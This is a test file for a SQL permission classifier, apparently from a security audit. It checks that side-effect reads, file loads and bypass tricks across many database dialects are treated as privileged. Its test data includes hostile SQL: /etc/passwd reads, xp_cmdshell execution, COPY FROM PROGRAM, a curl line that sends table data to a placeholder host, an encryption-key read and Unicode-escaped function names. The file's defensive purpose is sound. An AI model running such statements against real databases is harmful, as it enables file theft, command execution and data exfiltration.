/**
 * Reads that are not reads (security audit 2026-12, P1 / P2).
 *
 * A SELECT that calls `pg_terminate_backend`, `pg_read_file`, `OPENROWSET`,
 * `UTL_HTTP.REQUEST`, ClickHouse `url()` … kills sessions, reads server files
 * or reaches another server. `COPY … PROGRAM`, `COPY … TO '<file>'` and
 * `LOAD DATA INFILE` run programs or touch server files, and were priced as
 * plain row changes. Each must need `ddl` — what CALL / EXEC / DO need — so a
 * read-only role cannot run it.
 */
import { describe, expect, it } from 'vitest';
import { requiresWritePermission, sqlStatementCategories } from './sql-splitter.js';
import { implicitCommitReason } from './implicit-commit.js';

const needsDdl = (sql: string, dialect?: string) => sqlStatementCategories(sql, dialect).includes('ddl');

describe('side-effect functions inside a read need ddl', () => {
  it.each([
    // PostgreSQL family
    ['postgres', 'SELECT pg_terminate_backend(pid) FROM pg_stat_activity'],
    ['postgres', 'SELECT pg_catalog.pg_cancel_backend(1)'],
    ['postgres', 'SELECT "pg_reload_conf"()'],
    ['postgres', 'SELECT pg_catalog."pg_read_file"(\'/etc/passwd\')'],
    ['postgres', "SELECT pg_read_file('/etc/passwd')"],
    ['postgres', "SELECT * FROM pg_ls_dir('.')"],
    ['postgres', "SELECT lo_import('/etc/passwd')"],
    ['postgres', "SELECT lo_export(1, '/tmp/x')"],
    ['postgres', "SELECT * FROM dblink('host=x', 'select 1') AS t(a int)"],
    ['postgres', "SELECT dblink_exec('dbname=x', 'DROP TABLE t')"],
    ['postgres', "SELECT set_config('default_transaction_read_only', 'off', false)"],
    ['postgres', "SELECT query_to_xml('delete from t returning *', true, false, '')"],
    ['postgres', 'WITH x AS (SELECT pg_terminate_backend(1)) SELECT * FROM x'],
    ['postgres', 'SELECT * FROM (SELECT PG_TERMINATE_BACKEND(1)) s'],
    ['postgres', 'SELECT * FROM a JOIN b ON pg_terminate_backend(b.pid)'],
    ['postgres', 'SELECT pg_terminate_backend /* c */ (1)'],
    ['postgres', 'EXPLAIN ANALYZE SELECT pg_terminate_backend(1)'],
    ['cockroachdb', 'SELECT pg_cancel_backend(1)'],
    ['cockroachdb', 'SELECT crdb_internal.force_panic()'],
    ['yugabytedb', 'SELECT pg_terminate_backend(1)'],
    ['redshift', 'SELECT pg_terminate_backend(1)'],
    // SQL Server
    ['sqlserver', "SELECT * FROM OPENQUERY(srv, 'SELECT 1')"],
    ['sqlserver', "SELECT * FROM OPENROWSET('SQLNCLI', 'Server=x;Trusted_Connection=yes;', 'EXEC xp_cmdshell ''dir''')"],
    ['sqlserver', "SELECT * FROM OPENROWSET(BULK 'C:\\secret.txt', SINGLE_CLOB) x"],
    ['azuresql', "SELECT * FROM OPENDATASOURCE('SQLNCLI', 'Data Source=x').db.dbo.t"],
    ['sqlserver', "SELECT sys.xp_cmdshell('dir')"],
    ['sqlserver', "SELECT [xp_dirtree]('C:\\')"],
    // Oracle
    ['oracle', "SELECT UTL_HTTP.REQUEST('http://x') FROM dual"],
    ['oracle', "SELECT SYS.UTL_FILE.FOPEN('D', 'f', 'r') FROM dual"],
    ['oracle', "SELECT DBMS_PIPE.SEND_MESSAGE('p') FROM dual"],
    ['oracle', 'SELECT "DBMS_JAVA"."RUNJAVA"(\'x\') FROM dual'],
    ['oracle', "SELECT HTTPURITYPE('http://x').getclob() FROM dual"],
    // ClickHouse
    ['clickhouse', "SELECT * FROM url('http://x', CSV)"],
    ['clickhouse', "SELECT * FROM file('x.csv')"],
    ['clickhouse', "SELECT * FROM executable('x.sh', TSV, 'a String')"],
    ['clickhouse', "SELECT * FROM s3('http://x')"],
    ['clickhouse', "SELECT * FROM remote('h', db.t)"],
    ['clickhouse', "INSERT INTO FUNCTION file('out.csv') SELECT 1"],
    // Db2
    ['db2', "VALUES ADMIN_CMD('REORG TABLE t')"],
    ['db2', "SELECT * FROM TABLE(SYSPROC.ADMIN_CMD('x')) t"],
    ['db2', "VALUES SYSIBMADM.UTL_FILE.FOPEN('D', 'f', 'r')"],
    // MySQL family
    ['mysql', "SELECT LOAD_FILE('/etc/passwd')"],
    ['mariadb', "SELECT load_file('/etc/passwd')"],
    ['mysql', 'SELECT 1 /*! , LOAD_FILE(0x2f) */'],
    ['mysql', "SELECT sys_exec('id')"],
    // SQLite, DuckDB (both run inside the Fox server)
    ['sqlite', "SELECT load_extension('x')"],
    ['duckdb', "SELECT * FROM read_text('/etc/passwd')"],
    ['duckdb', "SELECT * FROM read_csv_auto('/etc/passwd')"],
    ['duckdb', "SELECT * FROM '/etc/passwd.csv'"],
    ['duckdb', 'SELECT * FROM "/data/x.parquet"'],
    ['duckdb', "SELECT getenv('FOXFLOW_ENCRYPTION_KEY')"],
    // No dialect: every list.
    [undefined, 'SELECT pg_terminate_backend(1)'],
    [undefined, "SELECT * FROM OPENROWSET('a', 'b', 'c')"],
  ] as const)('%s: %s', (dialect, sql) => {
    expect(needsDdl(sql, dialect), sql).toBe(true);
    expect(requiresWritePermission(sql, dialect), sql).toBe(true);
  });
});

describe('ordinary names stay reads', () => {
  it.each([
    ['clickhouse', 'SELECT file, url FROM t'],
    ['clickhouse', 'SELECT * FROM url'],
    ['clickhouse', 'SELECT url AS remote FROM s3'],
    ['postgres', 'SELECT file, url FROM t WHERE url(1) IS NULL'], // `url` is only ClickHouse's
    ['postgres', "SELECT 'pg_terminate_backend(1)' AS s"],
    ['postgres', 'SELECT 1 -- pg_terminate_backend(1)'],
    ['postgres', 'SELECT count(*), lower(name), pg_typeof(1) FROM t'],
    ['postgres', 'SELECT * FROM pg_stat_activity'],
    ['postgres', "SELECT current_setting('search_path')"],
    ['oracle', "SELECT DBMS_METADATA.GET_DDL('TABLE', 'T') FROM dual"],
    ['oracle', 'SELECT * FROM TABLE(DBMS_XPLAN.DISPLAY)'],
    ['oracle', 'SELECT s.nextval FROM dual'],
    ['db2', 'SELECT * FROM TABLE(SYSPROC.MON_GET_TABLE(NULL, NULL, -2)) t'],
    ['db2', "SELECT * FROM TABLE(SYSPROC.ADMIN_GET_TAB_INFO('S', 'T')) t"],
    ['mysql', 'SELECT * FROM t'],
    ['sqlserver', 'SELECT name FROM sys.tables'],
    ['duckdb', 'SELECT * FROM t JOIN "u" USING (id)'],
  ] as const)('%s: %s', (dialect, sql) => {
    expect(sqlStatementCategories(sql, dialect), sql).toEqual(['read']);
  });

  it('a table named like a function keeps its column list', () => {
    expect(sqlStatementCategories('INSERT INTO url (a) VALUES (1)', 'clickhouse')).toEqual(['dml']);
    expect(sqlStatementCategories('CREATE TABLE file (a Int32) ENGINE = Memory', 'clickhouse')).toEqual(['ddl']);
  });
});

describe('server files and programs in bulk load / export need ddl', () => {
  it.each([
    ['postgres', "COPY t FROM PROGRAM 'id'"],
    ['postgres', "COPY t TO '/tmp/x'"],
    ['postgres', "COPY (SELECT 1) TO '/tmp/x'"],
    ['postgres', "COPY t (a, b) FROM '/etc/passwd' WITH (FORMAT csv)"],
    ['postgres', "copy t to program 'curl -d @- http://x'"],
    ['duckdb', "COPY t TO 'out.parquet' (FORMAT parquet)"],
    ['mysql', "LOAD DATA INFILE '/etc/passwd' INTO TABLE t"],
    ['mysql', "LOAD DATA LOCAL INFILE '/etc/passwd' INTO TABLE t"],
    ['mariadb', "LOAD XML INFILE '/x.xml' INTO TABLE t"],
    ['mysql', "SELECT * FROM t INTO OUTFILE '/tmp/x'"],
    ['mysql', "SELECT * INTO DUMPFILE '/tmp/x' FROM t"],
    ['redshift', "UNLOAD ('select * from t') TO 's3://b/k' IAM_ROLE 'arn:x'"],
  ] as const)('%s: %s', (dialect, sql) => {
    expect(needsDdl(sql, dialect), sql).toBe(true);
  });

  it('COPY through the client connection stays a row change', () => {
    expect(sqlStatementCategories('COPY t FROM STDIN', 'postgres')).toEqual(['dml']);
    expect(sqlStatementCategories('COPY (SELECT 1) TO STDOUT WITH (FORMAT csv)', 'postgres')).toEqual(['dml']);
    expect(sqlStatementCategories('COPY t (a, b) FROM stdin', 'cockroachdb')).toEqual(['dml']);
  });
});

describe('the price is not an implicit commit', () => {
  it('a side-effect read or a file load does not end a MySQL / CockroachDB transaction', () => {
    expect(implicitCommitReason('mysql', "SELECT LOAD_FILE('/x')")).toBeNull();
    expect(implicitCommitReason('mysql', "LOAD DATA INFILE '/x' INTO TABLE t")).toBeNull();
    expect(implicitCommitReason('cockroachdb', 'SELECT pg_cancel_backend(1)')).toBeNull();
  });
});

describe('the side-effect scan stays linear', () => {
  it('on long qualified names, many calls and many parentheses', () => {
    const t0 = Date.now();
    sqlStatementCategories('SELECT ' + 'a.'.repeat(30000) + 'b(1)');
    sqlStatementCategories('SELECT ' + 'f(a.b.c(1)),'.repeat(5000) + '1');
    sqlStatementCategories('SELECT ' + '('.repeat(50000));
    sqlStatementCategories(('x.'.repeat(500) + '(').repeat(100));
    expect(Date.now() - t0).toBeLessThan(5000);
  });
});

describe('second review pass: bypasses (security audit 2026-12)', () => {
  it.each([
    // PostgreSQL U&"…" names: \XXXX, \+XXXXXX and a UESCAPE character.
    ['postgres', `SELECT U&"\\0070g_read_file"('/etc/passwd')`],
    ['postgres', `SELECT U&"\\+000070g_read_file"('/etc/passwd')`],
    ['postgres', `SELECT U&"!0070g_read_file" UESCAPE '!'('/etc/passwd')`],
    ['postgres', `SELECT pg_catalog.U&"\\0070g_terminate_backend"(1)`],
    ['cockroachdb', `SELECT U&"\\0070g_cancel_backend"(1)`],
    ['postgres', `SELECT U&"\\zzzz"(1)`], // undecodable: fail closed
    // Built-ins that run SQL from a string.
    ['postgres', `SELECT * FROM ts_stat('SELECT to_tsvector(pg_read_file(''/etc/passwd''))')`],
    ['postgres', `SELECT ts_rewrite('a'::tsquery, 'SELECT t, s FROM aliases')`],
    ['postgres', `SELECT * FROM crosstab('select 1,2,3') AS t(a int, b int)`],
    ['postgres', `SELECT * FROM crosstab3('select 1,2,3')`],
    ['postgres', `SELECT * FROM connectby('t', 'id', 'pid', '1', 0) AS t(a int)`],
    ['postgres', `SELECT cron.schedule('* * * * *', 'DELETE FROM t')`],
    ['postgres', `SELECT pg_background_launch('DELETE FROM t')`],
    ['postgres', `SELECT * FROM dblink('h', 'q') AS (a int)`],
    // DuckDB
    ['duckdb', `SELECT * FROM query('SELECT * FROM read_text(''/etc/passwd'')')`],
    ['duckdb', `SELECT * FROM query_table('t')`],
    ['duckdb', `SELECT * FROM t, 'x.csv'`],
    ['duckdb', `SELECT * FROM t JOIN u ON true, '/etc/passwd'`],
    ['duckdb', `DESCRIBE 'x.csv'`],
    ['duckdb', `SUMMARIZE 'x.parquet'`],
    ['duckdb', `SELECT * FROM "x.csv"`],
    // SQL Server: the open* rowset functions are calls even after INTO.
    ['sqlserver', `INSERT INTO OPENQUERY(lnk, 'SELECT a FROM t') VALUES (1)`],
    ['sqlserver', `INSERT INTO OPENROWSET('SQLNCLI', 'Server=x;', 'SELECT a FROM t') VALUES (1)`],
    ['sqlserver', `SELECT * FROM sys.dm_os_enumerate_filesystem('C:\\', '*')`],
    ['sqlserver', `SELECT * FROM sys.dm_os_file_exists('C:\\x')`],
    // Oracle: HTTPURITYPE's static constructor.
    ['oracle', `SELECT HTTPURITYPE.CREATEURI('http://x').getclob() FROM dual`],
  ] as const)('%s: %s', (dialect, sql) => {
    expect(needsDdl(sql, dialect), sql).toBe(true);
  });

  it.each([
    ['db2', `SELECT * FROM TABLE(SYSPROC.AUTH_LIST_AUTHORITIES_FOR_AUTHID('U', 'U')) t`],
    ['clickhouse', `WITH file (a) AS (SELECT 1) SELECT * FROM file`],
    ['duckdb', `SELECT * FROM "my.table"`],
    ['duckdb', `SELECT 'a', 'b.csv' FROM t`],
    ['duckdb', `SELECT * FROM t WHERE a IN ('x.csv', 'y.csv')`],
    ['postgres', `SELECT table_to_xml('t', true, false, '')`],
    ['postgres', `SELECT U&"d\\0061ta" FROM t`],
  ] as const)('stays a read: %s: %s', (dialect, sql) => {
    expect(sqlStatementCategories(sql, dialect), sql).toEqual(['read']);
  });
});
